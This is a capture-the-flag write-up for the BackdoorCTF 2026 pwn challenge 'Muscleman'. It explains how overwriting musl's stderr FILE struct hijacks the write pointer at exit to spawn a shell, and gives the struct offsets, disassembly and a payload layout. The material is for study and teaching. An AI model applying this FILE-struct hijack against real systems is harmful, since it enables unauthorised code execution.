# Muscleman

**Event:** BackdoorCTF 2026
**Category:** pwn
**Flag:** `flag{evenintheeraofdoomfsopisjustsoso..}`

---

## The challenge

A small ELF with a bundled `libc.so` (musl) and the hint "someone with musl
knows". It prints `GO GO GO GO`, leaks a pointer, reads one line, and exits.

## Triage

The binary is not stripped and comes with debug info, which makes this quick:

```
main:
  puts("GO GO GO GO")
  printf("%p", &puts)          # leak
  fgets(buf, 0xff, stdin)      # buf at rbp-0x1010
  memcpy(stderr, buf, 0x100)   # 256 bytes into the musl FILE struct
```

That `memcpy` is the whole bug. The destination is the `FILE` for `stderr`, not a
local buffer. Up to 255 bytes of input (a newline-terminated string) are copied
over the first 256 bytes of musl's `struct _IO_FILE`, and the process then
returns from `main` and exits normally. On exit musl walks its open streams and
flushes them, using function pointers that now come from our bytes.

## The musl FILE layout

The bundled `libc.so` still has debug info, so `ptype FILE` gives the layout
directly. The fields that matter for `close_file` in this musl:

| Offset | Field |
|---|---|
| 0x28 | `wpos` |
| 0x38 | `wbase` |
| 0x48 | `write` (function pointer) |
| 0x8c | `lock` |

Reading `__stdio_exit` -> `close_file` in the same libc:

```
mov  eax, [rdi+0x8c]       ; lock
test eax, eax
jns  __lockfile            ; negative skips locking
mov  rax, [rbp+0x38]       ; wbase
cmp  [rbp+0x28], rax       ; wpos != wbase ?
je   skip
xor  edx, edx
xor  esi, esi
mov  rdi, rbp              ; FILE* itself
call [rbp+0x48]            ; write(FILE*, 0, 0)
```

So if we set `lock = -1`, `wpos != wbase`, and `write = system`, exit calls
`system(FILE*)`. The FILE struct lives at the start of our buffer, so putting
`"sh\0"` at offset 0 makes that call `system("sh")`.

## Payload

Built at runtime from the leaked `puts` address (PIE + ASLR both covered by the
leak):

```
libc      = leaked_puts - 0x570cd      # puts in bundled libc
payload[0x00:0x04] = b"sh\0"           # flags field doubles as the command
payload[0x28:0x30] = p64(1)            # wpos
payload[0x38:0x40] = p64(0)            # wbase
payload[0x48:0x50] = p64(libc + 0x4955a)   # write = system
payload[0x8c:0x90] = p32(0xffffffff)   # lock = -1
```

The input is read with `fgets`, so the payload cannot contain a newline byte;
`exploit.py` asserts that before sending. After the send, the process exits into
`system("sh")` and we feed commands to the shell, which gives us the flag.

## Notes

- The offsets `puts = 0x570cd`, `system = 0x4955a` are from the bundled musl
  libc, not glibc.
- `lock = -1` is what makes the path skip `__lockfile` and reach the call without
  hanging on a fake lock.
- `exploit.py` runs locally (`process`) or remotely (`remote` argument). The
  remote host is the challenge's nc endpoint.

## Screenshots

![Muscleman PoC 1: 01_leak](../images/writeups/backdoorctf-2026-muscleman-1.png)

![Muscleman PoC 2: 02_payload](../images/writeups/backdoorctf-2026-muscleman-2.png)

![Muscleman PoC 3: 03_shell](../images/writeups/backdoorctf-2026-muscleman-3.png)

![Muscleman PoC 4: 04_flag](../images/writeups/backdoorctf-2026-muscleman-4.png)

![Muscleman PoC 5: poc_21](../images/writeups/backdoorctf-2026-muscleman-5.png)
